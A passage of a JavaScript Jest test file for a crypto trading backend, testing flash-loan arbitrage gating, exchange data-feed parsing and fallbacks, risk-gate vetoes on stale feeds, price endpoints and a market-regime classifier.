      flashSvc.tryExecuteArbitrage = async (opp) => {
        if (!captured) captured = opp;
        return { executed: false };
      };

      await arb.findOpportunities();
      expect(captured).toBeDefined();
      // The quote is for the flash size now.
      expect(quoteCmds.length).toBeGreaterThan(0);
      expect(quoteCmds[0]).toContain("--amount 0.01");
      expect(quoteCmds[0].includes("--amount 0.001")).toBe(false);
      // Profit is measured at the flash size: 101 - 100 = 1.
      expect(captured.expectedProfitUsd).toBe(1);
      // Premium is 0.09% of the from-leg value — no 10x.
      expect(captured.premiumUsd).toBe(0.09);
      // The flash amount is the quote size (0.01 ETH = 1e16 wei).
      expect(captured.flashAmount).toBe("10000000000000000");
    } finally {
      arb.runMM = origRunMM;
      flashSvc.tryExecuteArbitrage = origTry;
      if (savedCliPath === undefined) delete process.env.MM_CLI_PATH;
      else process.env.MM_CLI_PATH = savedCliPath;
      if (savedLive === undefined) delete process.env.ENABLE_LIVE_EXECUTION;
      else process.env.ENABLE_LIVE_EXECUTION = savedLive;
    }
  });

  it("gates the dead-code executeArbitrage behind ENABLE_LIVE_EXECUTION and honours MM_CLI_PATH", async () => {
    const arb = require("./services/ArbitrageEngine");
    const origRunMM = arb.runMM;
    const savedLive = process.env.ENABLE_LIVE_EXECUTION;
    const savedCliPath = process.env.MM_CLI_PATH;
    let mmCalls = 0;
    try {
      arb.runMM = async () => {
        mmCalls++;
        return { ok: true, data: { transaction: { hash: "0xGATE" } } };
      };
      // Flag off -> refused, mm never called.
      delete process.env.ENABLE_LIVE_EXECUTION;
      const refused = await arb.executeArbitrage("ETH", "USDC", 0.01);
      expect(refused.executed).toBe(false);
      expect(refused.reason).toBe("LIVE_EXECUTION_DISABLED");
      expect(mmCalls).toBe(0);

      // Flag on -> runs (against the stubbed mm).
      process.env.ENABLE_LIVE_EXECUTION = "true";
      const ran = await arb.executeArbitrage("ETH", "USDC", 0.01);
      expect(ran.executed).toBe(true);
      expect(mmCalls).toBe(1);

      // The binary is resolved per call from MM_CLI_PATH.
      process.env.MM_CLI_PATH = "/tmp/fake-mm-p8-test";
      expect(arb.resolveMmBinary()).toBe("/tmp/fake-mm-p8-test");
    } finally {
      arb.runMM = origRunMM;
      if (savedLive === undefined) delete process.env.ENABLE_LIVE_EXECUTION;
      else process.env.ENABLE_LIVE_EXECUTION = savedLive;
      if (savedCliPath === undefined) delete process.env.MM_CLI_PATH;
      else process.env.MM_CLI_PATH = savedCliPath;
    }
  });

  it("aborts on a definite pre-broadcast revert and proceeds when simulation is unavailable", async () => {
    // Hermetic: the `mm` on this machine is authenticated against Dan's
    // real server wallet. The fake below only ever FAILS, and the
    // revert case proves mm is never invoked at all (empty log).
    const logFile = path.join(os.tmpdir(), "fake-mm-p8-sim-" + Date.now() + ".log");
    fs.writeFileSync(logFile, "");
    const fakeMm = writeFakeMm(
      "const fs = require('fs');\n" +
      "fs.appendFileSync(process.env.FAKE_MM_LOG, process.argv.slice(2).join(' ') + '\\n');\n" +
      "console.log(JSON.stringify({ ok: false, error: { message: 'simulated wallet failure' } }));\n" +
      "process.exit(1);\n");
    const { flashSvc, modPath } = requireFlashSvc({
      ENABLE_LIVE_EXECUTION: "true",
      TRADE_ARENA_ENGINE_ADDRESS: "0x0000000000000000000000000000000000000001",
      MM_CLI_PATH: fakeMm,
      FAKE_MM_LOG: logFile
    });
    const { svc: testSvc, file } = freshService();
    try {
      flashSvc.setRiskService(testSvc);

      // Definite revert -> aborts before the wallet, mm never called.
      const reverted = await flashSvc.tryExecuteArbitrage(goodArb(), {
        auditLog: () => {},
        simulateTx: async () => ({ available: true, ok: false, error: "execution reverted" })
      });
      expect(reverted.executed).toBe(false);
      expect(reverted.reason).toBe("SIMULATION_REVERTED");
      expect(fs.readFileSync(logFile, "utf8")).toBe("");

      // Simulation unavailable -> falls back to the gate's approval and
      // reaches the wallet (which fails at the fake, as expected).
      let threw = null;
      try {
        await flashSvc.tryExecuteArbitrage(goodArb(), {
          auditLog: () => {},
          simulateTx: async () => ({ available: false })
        });
      } catch (e) { threw = e; }
      expect(threw).toBeDefined();
      expect(threw.code).toBe("MM_CLI_ERROR");
      expect(fs.readFileSync(logFile, "utf8").length).toBeGreaterThan(0);
    } finally {
      flashSvc.setRiskService(null);
      releaseFlashSvc(modPath, ["ENABLE_LIVE_EXECUTION", "TRADE_ARENA_ENGINE_ADDRESS", "MM_CLI_PATH", "FAKE_MM_LOG"]);
      cleanup(file);
      try { fs.unlinkSync(fakeMm); } catch (e) { /* already gone */ }
      try { fs.unlinkSync(logFile); } catch (e) { /* already gone */ }
    }
  });

  it("accounts gas from the receipt when one is available, and keeps the estimate otherwise", async () => {
    // Fake mm that SUCCEEDS and returns a tx hash.
    const fakeMm = writeFakeMm(
      "console.log(JSON.stringify({ ok: true, data: { transaction: { hash: '0xRECEIPT123', blockNumber: 1, gasUsed: '21000', gasCostETH: '0.00001' } } }));\n");
    const { flashSvc, modPath } = requireFlashSvc({
      ENABLE_LIVE_EXECUTION: "true",
      TRADE_ARENA_ENGINE_ADDRESS: "0x0000000000000000000000000000000000000001",
      MM_CLI_PATH: fakeMm
    });
    const { svc: testSvc, file } = freshService();
    try {
      flashSvc.setRiskService(testSvc);
      const receiptProvider = {
        getTransactionReceipt: async (hash) =>
          hash === "0xRECEIPT123"
            ? { status: 1, gasUsed: 21000n, gasPrice: 20000000000n, blockNumber: 1 }
            : null
      };
      const opts = {
        auditLog: () => {},
        simulateTx: async () => ({ available: false }),
        receiptProvider,
        ethPriceUsd: 3000
      };

      // Receipt gas: 21,000 * 20 gwei = 0.00042 ETH * $3,000 = $1.26.
      // Gate net was 10 - 0.09 - 1.50 = 8.41; actual net is
      // 8.41 - (1.26 - 1.50) = 8.65.
      const withReceipt = await flashSvc.tryExecuteArbitrage(goodArb(), opts);
      expect(withReceipt.executed).toBe(true);
      expect(withReceipt.gasEstimated).toBe(false);
      expect(withReceipt.gasUsd).toBe(1.26);
      expect(withReceipt.netProfitUsd).toBe(8.65);
      expect(testSvc.getStatus().arbDailyGasUsd).toBe(1.26);

      // No receipt -> the estimate is kept and flagged as estimated.
      const noReceiptSvc = testSvc;
      const withoutReceipt = await flashSvc.tryExecuteArbitrage(goodArb(), {
        ...opts,
        receiptProvider: { getTransactionReceipt: async () => null }
      });
      expect(withoutReceipt.executed).toBe(true);
      expect(withoutReceipt.gasEstimated).toBe(true);
      expect(withoutReceipt.gasUsd).toBe(1.5);
      expect(withoutReceipt.netProfitUsd).toBe(8.41);
      expect(noReceiptSvc.getStatus().arbDailyGasUsd).toBe(2.76);
    } finally {
      flashSvc.setRiskService(null);
      releaseFlashSvc(modPath, ["ENABLE_LIVE_EXECUTION", "TRADE_ARENA_ENGINE_ADDRESS", "MM_CLI_PATH"]);
      cleanup(file);
      try { fs.unlinkSync(fakeMm); } catch (e) { /* already gone */ }
    }
  });

  it("reads the contract allowlist from one helper", () => {
    const { flashSvc, modPath } = requireFlashSvc({
      ENABLE_LIVE_EXECUTION: "true",
      TRADE_ARENA_ENGINE_ADDRESS: "0x0000000000000000000000000000000000000001"
    });
    try {
      delete process.env.ARB_ALLOWLISTED_CONTRACTS;
      expect(flashSvc.getArbAllowlist()).toEqual([]);
      process.env.ARB_ALLOWLISTED_CONTRACTS = "0xaaa, 0xbbb ,";
      expect(flashSvc.getArbAllowlist()).toEqual(["0xaaa", "0xbbb"]);
    } finally {
      delete process.env.ARB_ALLOWLISTED_CONTRACTS;
      releaseFlashSvc(modPath, ["ENABLE_LIVE_EXECUTION", "TRADE_ARENA_ENGINE_ADDRESS"]);
    }
  });
});

describe("Phase 2 — DataFeedService (audit §8.2)", () => {
  const { DataFeedService } = require("./services/DataFeedService.js");

  // Fixtures use the exact shapes the live venues returned on 2026-11-30.
  const okxFunding = { code: "0", data: [{ fundingRate: "0.0000482407840855", fundingTime: "1796054400000", nextFundingTime: "1796083200000", instId: "BTC-USDT-SWAP" }] };
  const okxOi = { code: "0", data: [{ instId: "BTC-USDT-SWAP", oi: "3231866.36", oiCcy: "32318.66", oiUsd: "1922323806.52", ts: "1796027613681" }] };
  const okxBooks = { code: "0", data: [{ asks: [["101", "1", "0", "1"], ["102", "1", "0", "1"]], bids: [["100", "1", "0", "1"], ["99", "1", "0", "1"]] }] };
  const okxLiq = { code: "0", data: [{ details: [{ bkPx: "59491.8", posSide: "long", side: "sell", sz: "18", ts: "1796027463268" }, { bkPx: "59000", posSide: "short", side: "buy", sz: "2", ts: "1796027460000" }], instId: "BTC-USDT-SWAP" }] };
  const binanceDepth = { lastUpdateId: 1, bids: [["100", "1"], ["99", "1"]], asks: [["101", "1"], ["102", "1"]] };
  const hlCtx = [{ universe: [{ name: "BTC" }, { name: "ETH" }] }, [{ funding: "-0.0000212012", openInterest: "38014.24142", markPx: "59528.0" }, { funding: "0.00001", openInterest: "100", markPx: "1600" }]];
  const hlBook = { coin: "BTC", levels: [[{ px: "100", sz: "1", n: 1 }, { px: "99", sz: "1", n: 1 }], [{ px: "101", sz: "1", n: 1 }, { px: "102", sz: "1", n: 1 }]] };

  // Fake fetch: routes by URL substring, records calls. Values may be
  // { status, body } or Error to throw.
  const makeFetch = (routes) => {
    const calls = [];
    const fetchImpl = async (url, opts) => {
      calls.push(String(url));
      for (const [match, resp] of routes) {
        if (String(url).includes(match)) {
          if (resp instanceof Error) throw resp;
          return { ok: resp.status === undefined || resp.status < 400, status: resp.status || 200, json: async () => resp.body };
        }
      }
      throw new Error("unexpected URL " + url);
    };
    return { fetchImpl, calls };
  };

  const okRoutes = [
    ["okx.com/api/v5/public/funding-rate", { body: okxFunding }],
    ["okx.com/api/v5/public/open-interest", { body: okxOi }],
    ["okx.com/api/v5/market/books", { body: okxBooks }],
    ["okx.com/api/v5/public/liquidation-orders", { body: okxLiq }],
    ["api.binance.us/api/v3/depth", { body: binanceDepth }],
    ["api.hyperliquid.xyz/info", { body: hlCtx }],
  ];

  it("parses OKX funding rate from the live shape", async () => {
    const { fetchImpl } = makeFetch(okRoutes);
    let now = 1000000000000;
    const svc = new DataFeedService({ fetchImpl, now: () => now });
    const e = await svc.refresh("funding", "BTC");
    expect(e.status).toBe("fresh");
    expect(e.source).toBe("okx");
    expect(e.value.rate).toBeCloseTo(0.00004824, 8);
    expect(e.value.per).toBe("8h");
    expect(e.value.nextFundingTime).toBe(1796083200000);
  });

  it("parses OKX open interest and Binance US orderbook depth", async () => {
    const { fetchImpl } = makeFetch(okRoutes);
    const svc = new DataFeedService({ fetchImpl, now: () => 1000000000000 });
    const oi = await svc.refresh("openInterest", "BTC");
    expect(oi.status).toBe("fresh");
    expect(oi.value.oiUsd).toBeCloseTo(1922323806.52, 0);
    const book = await svc.refresh("orderbook", "BTC");
    expect(book.status).toBe("fresh");
    expect(book.source).toBe("binance-us");
    expect(book.value.market).toBe("spot");
    expect(book.value.bestBid).toBe(100);
    expect(book.value.bestAsk).toBe(101);
    expect(book.value.mid).toBeCloseTo(100.5, 2);
    expect(book.value.spreadBps).toBeCloseTo(99.5, 1);
    // 1% band: bids >= 99.495 (only the 100 bid) + asks <= 101.505 (only 101).
    expect(book.value.depth1pctUsd).toBe(201);
    // 2% band: both sides in full (199 + 203).
    expect(book.value.depth2pctUsd).toBe(402);
  });

  it("parses OKX filled liquidations with long/short split", async () => {
    const { fetchImpl } = makeFetch(okRoutes);
    const svc = new DataFeedService({ fetchImpl, now: () => 1000000000000 });
    const e = await svc.refresh("liquidations", "BTC");
    expect(e.status).toBe("fresh");
    expect(e.value.count).toBe(2);
    expect(e.value.totalUsd).toBeCloseTo(59491.8 * 18 + 59000 * 2, 0);
    expect(e.value.longUsd).toBeCloseTo(59491.8 * 18, 0);
    expect(e.value.shortUsd).toBeCloseTo(59000 * 2, 0);
  });

  it("falls back to Hyperliquid when OKX fails, and maps WETH to ETH", async () => {
    const routes = [
      ["okx.com/api/v5/public/funding-rate", new Error("HTTP 500")],
      ["api.hyperliquid.xyz/info", { body: hlCtx }],
    ];
    const { fetchImpl, calls } = makeFetch(routes);
    const svc = new DataFeedService({ fetchImpl, now: () => 1000000000000 });
    const e = await svc.refresh("funding", "WETH");
    expect(e.status).toBe("fresh");
    expect(e.source).toBe("hyperliquid");
    expect(e.value.rate).toBeCloseTo(0.00001, 8);
    expect(calls.some((u) => u.includes("ETH-USDT-SWAP"))).toBe(true);
  });

  it("rejects an out-of-range funding value instead of serving it", async () => {
    const routes = [
      ["okx.com/api/v5/public/funding-rate", { body: { code: "0", data: [{ fundingRate: "0.5", fundingTime: "1", nextFundingTime: "2" }] } }],
      ["api.hyperliquid.xyz/info", { body: hlCtx }],
    ];
    const { fetchImpl } = makeFetch(routes);
    const svc = new DataFeedService({ fetchImpl, now: () => 1000000000000 });
    const e = await svc.refresh("funding", "BTC");
    // 0.5 (50% per 8h) is rejected as an outlier; Hyperliquid's real rate wins.
    expect(e.source).toBe("hyperliquid");
    expect(e.value.rate).toBeCloseTo(-0.0000212, 8);
  });

  it("rejects a crossed orderbook and falls through to the next venue", async () => {
    const routes = [
      ["api.binance.us/api/v3/depth", { body: { lastUpdateId: 1, bids: [["102", "1"]], asks: [["101", "1"]] } }],
      ["okx.com/api/v5/market/books", { body: okxBooks }],
    ];
    const { fetchImpl } = makeFetch(routes);
    const svc = new DataFeedService({ fetchImpl, now: () => 1000000000000 });
    const e = await svc.refresh("orderbook", "BTC");
    expect(e.source).toBe("okx");
    expect(e.value.market).toBe("perp");
  });

  it("refuses stablecoin symbols for derivatives feeds without fetching", async () => {
    const { fetchImpl, calls } = makeFetch(okRoutes);
    const svc = new DataFeedService({ fetchImpl, now: () => 1000000000000 });
    const e = await svc.refresh("funding", "USDT");
    expect(e.status).toBe("unavailable");
    expect(e.value).toBe(null);
    expect(e.error).toContain("stablecoin");
    expect(calls.length).toBe(0);
  });

  it("marks values stale past their max age and requireFresh lists them", async () => {
    const { fetchImpl } = makeFetch(okRoutes);
    let now = 1000000000000;
    const svc = new DataFeedService({ fetchImpl, now: () => now });
    await svc.refresh("funding", "BTC");
    expect(svc.isFresh("funding", "BTC")).toBe(true);
    now += 31 * 60 * 1000; // past the 30-min funding max age
    expect(svc.isFresh("funding", "BTC")).toBe(false);
    expect(svc.get("funding", "BTC").status).toBe("stale");
    const req = svc.requireFresh(["funding"], "BTC");
    expect(req.ok).toBe(false);
    expect(req.stale).toEqual(["funding"]);
    // A never-fetched feed counts as stale too.
    expect(svc.requireFresh(["openInterest"], "BTC").ok).toBe(false);
  });

  it("coalesces refreshes inside the interval and refetches after it", async () => {
    const { fetchImpl, calls } = makeFetch(okRoutes);
    let now = 1000000000000;
    const svc = new DataFeedService({ fetchImpl, now: () => now });
    await svc.refresh("funding", "BTC");
    await svc.refresh("funding", "BTC");
    expect(calls.filter((u) => u.includes("funding-rate")).length).toBe(1);
    now += 6 * 60 * 1000; // past the 5-min funding refresh interval
    await svc.refresh("funding", "BTC");
    expect(calls.filter((u) => u.includes("funding-rate")).length).toBe(2);
  });

  it("degrades gracefully when every provider fails: unavailable, never fake", async () => {
    const { fetchImpl } = makeFetch([
      ["okx.com", new Error("HTTP 500")],
      ["binance.us", new Error("HTTP 500")],
      ["hyperliquid", new Error("HTTP 500")],
    ]);
    const svc = new DataFeedService({ fetchImpl, now: () => 1000000000000 });
    const snap = await svc.getSnapshot("BTC");
    expect(snap.funding.status).toBe("unavailable");
    expect(snap.funding.value).toBe(null);
    expect(snap.openInterest.status).toBe("unavailable");
    expect(snap.orderbook.status).toBe("unavailable");
    expect(snap.liquidations.status).toBe("unavailable");
    expect(snap.spot.status).toBe("unavailable");
    expect(svc.requireFresh(["funding", "orderbook"], "BTC").ok).toBe(false);
  });

  it("keeps the last value as STALE on a failed refresh, with its original age", async () => {
    let failOkx = false;
    const fetchImpl = async (url) => {
      if (String(url).includes("funding-rate")) {
        if (failOkx) throw new Error("HTTP 500");
        return { ok: true, status: 200, json: async () => okxFunding };
      }
      if (String(url).includes("hyperliquid")) throw new Error("HTTP 500");
      throw new Error("unexpected URL " + url);
    };
    let now = 1000000000000;
    const svc = new DataFeedService({ fetchImpl, now: () => now });
    const first = await svc.refresh("funding", "BTC");
    expect(first.status).toBe("fresh");
    failOkx = true;
    now += 6 * 60 * 1000; // past refresh interval, so it retries upstream
    const second = await svc.refresh("funding", "BTC");
    expect(second.status).toBe("stale");
    expect(second.value.rate).toBeCloseTo(0.00004824, 8);
    expect(second.fetchedAt).toBe(1000000000000); // original fetch time, not now
    expect(second.error).toContain("refresh failed");
  });

  it("does not call Coinglass without a key, and does with one", async () => {
    const routes = [
      ["okx.com/api/v5/public/funding-rate", new Error("HTTP 500")],
      ["api.hyperliquid.xyz/info", new Error("HTTP 500")],
      ["open-api.coinglass.com", { body: { code: "0", data: [{ fundingRate: "0.0001" }] } }],
    ];
    const { fetchImpl, calls } = makeFetch(routes);
    const noKey = new DataFeedService({ fetchImpl, now: () => 1000000000000 });
    const e1 = await noKey.refresh("funding", "BTC");
    expect(e1.status).toBe("unavailable");
    expect(calls.some((u) => u.includes("coinglass"))).toBe(false);

    const { fetchImpl: fetch2, calls: calls2 } = makeFetch(routes);
    const withKey = new DataFeedService({ fetchImpl: fetch2, now: () => 1000000000000, coinglassApiKey: "test-key" });
    const e2 = await withKey.refresh("funding", "BTC");
    expect(e2.status).toBe("fresh");
    expect(e2.source).toBe("coinglass");
    expect(e2.value.rate).toBe(0.0001);
    expect(calls2.some((u) => u.includes("coinglass"))).toBe(true);
  });

  it("serves spot only through the injected provider, never by inventing it", async () => {
    const { fetchImpl } = makeFetch(okRoutes);
    const noProvider = new DataFeedService({ fetchImpl, now: () => 1000000000000 });
    const e1 = await noProvider.refresh("spot", "ETH");
    expect(e1.status).toBe("unavailable");
    expect(e1.value).toBe(null);

    const withProvider = new DataFeedService({
      fetchImpl,
      now: () => 1000000000000,
      spotProvider: async (sym) => ({ price: sym === "ETH" ? 2500 : null, fetchedAt: 999999999000, source: "coingecko-cache" }),
    });
    const p = await withProvider.getSpotPrice("ETH");
    expect(p.price).toBe(2500);
    expect(p.fetchedAt).toBe(999999999000);
    expect(p.stale).toBe(false);
    expect(p.source).toBe("coingecko-cache");
  });

  it("parses the Hyperliquid orderbook when Binance US and OKX both fail", async () => {
    const routes = [
      ["api.binance.us/api/v3/depth", new Error("HTTP 500")],
      ["okx.com/api/v5/market/books", new Error("HTTP 500")],
      ["api.hyperliquid.xyz/info", { body: hlBook }],
    ];
    const { fetchImpl } = makeFetch(routes);
    const svc = new DataFeedService({ fetchImpl, now: () => 1000000000000 });
    const e = await svc.refresh("orderbook", "BTC");
    expect(e.status).toBe("fresh");
    expect(e.source).toBe("hyperliquid");
    expect(e.value.bestBid).toBe(100);
    expect(e.value.bestAsk).toBe(101);
  });
});

describe("Phase 2 — Feed wiring: risk gate, worker, endpoints", () => {
  const fs = require("fs");
  const os = require("os");
  const path = require("path");
  const RiskManagementService = require("./services/RiskManagementService");

  function freshService(overrides = {}) {
    const file = path.join(os.tmpdir(), "risk-p2-test-" + Date.now() + "-" + Math.random().toString(36).slice(2) + ".json");
    const svc = new RiskManagementService({ stateFile: file, ...overrides });
    return { svc, file };
  }

  function cleanup(file) {
    for (const f of [file, file + ".tmp"]) {
      try { fs.unlinkSync(f); } catch (e) { /* already gone */ }
    }
  }

  // A minimal directional trade the gate would otherwise approve.
  function goodTrade(extra = {}) {
    return {
      botId: "b1", sizeUsd: 10, token: "WETH", entryPrice: 2500,
      stopLossPrice: 2375, requireStopLoss: true, leverage: 1,
      positions: [], dataValid: true, dataTimestamp: Date.now(), ...extra,
    };
  }

  it("vetoes on STALE_FEED when a required feed is not fresh, passes when fresh", () => {
    const { svc, file } = freshService();
    try {
      const stale = svc.evaluateTrade(goodTrade({
        feedHealth: { spot: { fresh: false, ageMs: 999999 } },
        requiredFeeds: ["spot"],
      }));
      expect(stale.approved).toBe(false);
      expect(stale.reasons).toContain("STALE_FEED");
      expect(stale.checks.feedHealth.passed).toBe(false);

      const fresh = svc.evaluateTrade(goodTrade({
        feedHealth: { spot: { fresh: true, ageMs: 1000 } },
        requiredFeeds: ["spot"],
      }));
      expect(fresh.approved).toBe(true);
      expect(fresh.checks.feedHealth.passed).toBe(true);
    } finally {
      cleanup(file);
    }
  });

  it("records the feed-health check as skipped when the caller supplies none", () => {
    const { svc, file } = freshService();
    try {
      const d = svc.evaluateTrade(goodTrade());
      expect(d.approved).toBe(true);
      expect(d.checks.feedHealth.skipped).toBe(true);
    } finally {
      cleanup(file);
    }
  });

  it("vetoes an arb on STALE_ORDERBOOK and records fresh depth in the decision", () => {
    const { svc, file } = freshService();
    try {
      const base = {
        grossProfitUsd: 10, premiumUsd: 0.09, gasUsd: 1.5,
        simulatedAt: Date.now(), simulationSource: "scanner",
      };
      const stale = svc.evaluateFlashloanTrade({
        ...base, orderbook: { depthUsd: 5000, fetchedAt: Date.now() - 600000, fresh: false, source: "okx" },
      });
      expect(stale.approved).toBe(false);
      expect(stale.reasons).toContain("STALE_ORDERBOOK");

      const fresh = svc.evaluateFlashloanTrade({
        ...base, orderbook: { depthUsd: 123456.78, fetchedAt: Date.now(), fresh: true, source: "binance-us" },
      });
      expect(fresh.approved).toBe(true);
      expect(fresh.checks.orderbook.passed).toBe(true);
      expect(fresh.checks.orderbook.detail).toContain("123456.78");

      const absent = svc.evaluateFlashloanTrade(base);
      expect(absent.approved).toBe(true);
      expect(absent.checks.orderbook.skipped).toBe(true);
    } finally {
      cleanup(file);
    }
  });

  it("worker prices from the injected feed service with the real fetch time, no hardcoded fallbacks", async () => {
    const worker = require("./services/AutonomousWorker");
    const fakePrices = { WETH: 2501.5, USDC: 1.0, WBTC: 65001, cbBTC: 65001, PEPE: 0.0000123, SOL: 146.5 };
    const fakeFeed = {
      getSpotPrice: async (token) => ({ price: fakePrices[token] ?? null, fetchedAt: 999999999000, stale: false, source: "fake" }),
    };
    try {
      worker.setDataFeedService(fakeFeed);
      const prices = await worker.getMarketPrices();
      expect(prices).toEqual(fakePrices);
      expect(worker._priceFeedStale).toBe(false);
      // The gate timestamp is the feed's fetch time, not Date.now().
      expect(worker._lastPriceAt).toBe(999999999000);
      expect(worker._priceFresh.WETH).toBe(true);
      expect(worker._priceAt.WETH).toBe(999999999000);
    } finally {
      worker.setDataFeedService(null);
    }
  });

  it("worker returns no prices at all when the feed is down — never the old hardcoded ones", async () => {
    const worker = require("./services/AutonomousWorker");
    const deadFeed = {
      getSpotPrice: async () => ({ price: null, fetchedAt: null, stale: true, source: null }),
    };
    try {
      worker.setDataFeedService(deadFeed);
      const prices = await worker.getMarketPrices();
      expect(prices).toEqual({});
      expect(worker._priceFeedStale).toBe(true);
      expect(worker._lastPriceAt).toBe(null);
      // The old hardcoded fallbacks (WETH 3200, WBTC 65000, SOL 145) must
      // never appear again.
      expect(JSON.stringify(prices).includes("3200")).toBe(false);
    } finally {
      worker.setDataFeedService(null);
    }
  });

  it("serves feed health and snapshots, and the arbitrage endpoint refuses to invent prices", async () => {
    const app = require("./server.js");
    const orig = app.dataFeedService;
    const fakeFeed = {
      getHealth: () => ({
        funding: { BTC: { status: "fresh", ageMs: 1000, source: "okx", value: { rate: 0.0001 } } },
        orderbook: { BTC: { status: "fresh", ageMs: 500, source: "binance-us", value: { mid: 60000 } } },
      }),
      getSnapshot: async (symbol) => ({
        symbol,
        funding: { status: "fresh", value: { rate: 0.0001, per: "8h" }, source: "okx", fetchedAt: 999999999000 },
        openInterest: { status: "fresh", value: { oiUsd: 1000000 }, source: "okx", fetchedAt: 999999999000 },
        orderbook: { status: "fresh", value: { mid: 60000, depth1pctUsd: 500000 }, source: "binance-us", fetchedAt: 999999999000 },
        liquidations: { status: "fresh", value: { count: 3, totalUsd: 100000 }, source: "okx", fetchedAt: 999999999000 },
        spot: { status: "fresh", value: { price: 60000 }, source: "coingecko-cache", fetchedAt: 999999999000 },
      }),
      getSpotPrice: async (token) => {
        if (token === "ETH") return { price: null, fetchedAt: null, stale: true, source: null };
        if (token === "BTC") return { price: 60000, fetchedAt: 999999999000, stale: false, source: "coingecko-cache" };
        return { price: null, fetchedAt: null, stale: true, source: null };
      },
    };
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    try {
      app.setDataFeedService(fakeFeed);

      let r = await fetch(base + "/api/market/feeds");
      expect(r.status).toBe(200);
      const feeds = await r.json();
      expect(feeds.success).toBe(true);
      expect(feeds.feeds.funding.BTC.status).toBe("fresh");

      r = await fetch(base + "/api/market/snapshot/BTC");
      expect(r.status).toBe(200);
      const snap = await r.json();
      expect(snap.success).toBe(true);
      expect(snap.snapshot.symbol).toBe("BTC");
      expect(snap.snapshot.funding.value.rate).toBe(0.0001);
      expect(snap.snapshot.orderbook.value.depth1pctUsd).toBe(500000);

      // ETH cannot be priced by the fake feed: the endpoint must 503 with
      // no opportunities — never the old hardcoded mock prices.
      r = await fetch(base + "/api/analyze/arbitrage", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ tokens: ["BTC", "ETH"], amount: 1000 }),
      });
      expect(r.status).toBe(503);
      const down = await r.json();
      expect(down.success).toBe(false);
      expect(down.error).toBe("PRICE_FEED_UNAVAILABLE");
      expect(down.opportunities).toEqual([]);
      expect(down.unavailable).toContain("ETH");
    } finally {
      app.setDataFeedService(orig);
      await new Promise((resolve) => srv.close(resolve));
    }
  });

  it("arbitrage endpoint computes real opportunities from feed prices when available", async () => {
    const app = require("./server.js");
    const orig = app.dataFeedService;
    const fakeFeed = {
      getHealth: () => ({}),
      getSnapshot: async (symbol) => ({ symbol }),
      getSpotPrice: async (token) => {
        const prices = { BTC: 60000, ETH: 2500 };
        return { price: prices[token] ?? null, fetchedAt: 999999999000, stale: false, source: "coingecko-cache" };
      },
    };
    const srv = app.listen(0);
    await new Promise((resolve) => srv.once("listening", resolve));
    const base = "http://127.0.0.1:" + srv.address().port;
    try {
      app.setDataFeedService(fakeFeed);
      const r = await fetch(base + "/api/analyze/arbitrage", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ tokens: ["BTC", "ETH"], amount: 1000 }),
      });
      expect(r.status).toBe(200);
      const body = await r.json();
      expect(body.success).toBe(true);
      expect(body.source).toBe("coingecko");
      expect(body.opportunities.length).toBe(1);
      expect(body.opportunities[0].priceA).toBe(60000);
      expect(body.opportunities[0].priceB).toBe(2500);
      expect(JSON.stringify(body).includes("fallback")).toBe(false);
    } finally {
      app.setDataFeedService(orig);
      await new Promise((resolve) => srv.close(resolve));
    }
  });
});

describe("Phase 3 — Regime + Market Force Matrix", () => {
  const fs = require("fs");
  const os = require("os");
  const path = require("path");
  const Regime = require("./services/RegimeService.js");
  const { MarketForceMatrix, DETECTORS } = require("./services/MarketForceMatrix.js");
  const RiskManagementService = require("./services/RiskManagementService");

  // Synthetic candles: closes + a fixed 0.2% high/low spread per bar.
  function candlesFrom(closes, opts) {
    opts = opts || {};
    const spread = opts.spread != null ? opts.spread : 0.002;
    const out = { open: [], high: [], low: [], close: closes.slice(), timestamp: [] };
    for (let i = 0; i < closes.length; i++) {
      const c = closes[i];
      out.open.push(c);
      out.high.push(c * (1 + spread));
      out.low.push(c * (1 - spread));
      out.timestamp.push(1700000000000 + i * 3600000);
    }
    if (opts.volume) out.volume = opts.volume.slice();
    if (opts.degraded) out.degraded = true;
    return out;
  }
  const risingCloses = () => { const c = []; for (let i = 0; i < 40; i++) c.push(100 + i * 0.8); return c; };
  const fallingCloses = () => { const c = []; for (let i = 0; i < 40; i++) c.push(131.2 - i * 0.8); return c; };
  const flatCloses = () => { const c = []; for (let i = 0; i < 40; i++) c.push(100 + 0.05 * Math.sin(i)); return c; };
  // Wide bars (3% spread each side = ~6% ATR%) force HIGH_VOL whatever RSI says.
  const wideCloses = () => { const c = []; for (let i = 0; i < 40; i++) c.push(100 + (i % 2 === 0 ? 0.3 : -0.3)); return c; };

  function risingCandles(opts) {
    const vols = new Array(40).fill(1000);
    vols[39] = 3000; // volume spike on the last bar
    return candlesFrom(risingCloses(), { volume: vols, ...(opts || {}) });
  }

  function fullSnapshot(overrides) {
    const base = {
      spot: { status: "fresh", value: { price: 60000 }, source: "coingecko-cache", fetchedAt: 1700000000000 },
      funding: { status: "fresh", value: { rate: 0.002, per: "8h" }, source: "okx", fetchedAt: 1700000000000 },
      openInterest: { status: "fresh", value: { oiUsd: 1000000000, oi: 16000 }, source: "okx", fetchedAt: 1700000000000 },
      orderbook: {
        status: "fresh",
        value: {
          mid: 60000, spreadBps: 3.3, bestBid: 59990, bestAsk: 60010,
          bids: [[59990, 10], [59980, 1]], asks: [[60010, 1], [60020, 1]],
        },
        source: "binance-us", fetchedAt: 1700000000000,
      },
      liquidations: { status: "fresh", value: { count: 12, totalUsd: 500000, longUsd: 400000, shortUsd: 100000 }, source: "okx", fetchedAt: 1700000000000 },
    };
    return { ...base, ...(overrides || {}) };
  }

  // ── Regime classifier ────────────────────────────────────────────────

  it("classifies all four regimes from candles", () => {
    expect(Regime.classifyCandles(candlesFrom(risingCloses())).regime).toBe("BULL");
    expect(Regime.classifyCandles(candlesFrom(fallingCloses())).regime).toBe("BEAR");
    expect(Regime.classifyCandles(candlesFrom(flatCloses())).regime).toBe("CHOP");
    expect(Regime.classifyCandles(candlesFrom(wideCloses(), { spread: 0.03 })).regime).toBe("HIGH_VOL");
  });

  it("boundary cases: thresholds are strict inequalities, price must confirm the trend", () => {
    // RSI exactly 60 is NOT bullish; 60.0001 is.
    expect(Regime.classifyFromIndicators(60, 3, 105, 100)).toBe("CHOP");
    expect(Regime.classifyFromIndicators(60.0001, 3, 105, 100)).toBe("BULL");
    // RSI exactly 40 is NOT bearish; 39.9999 is.
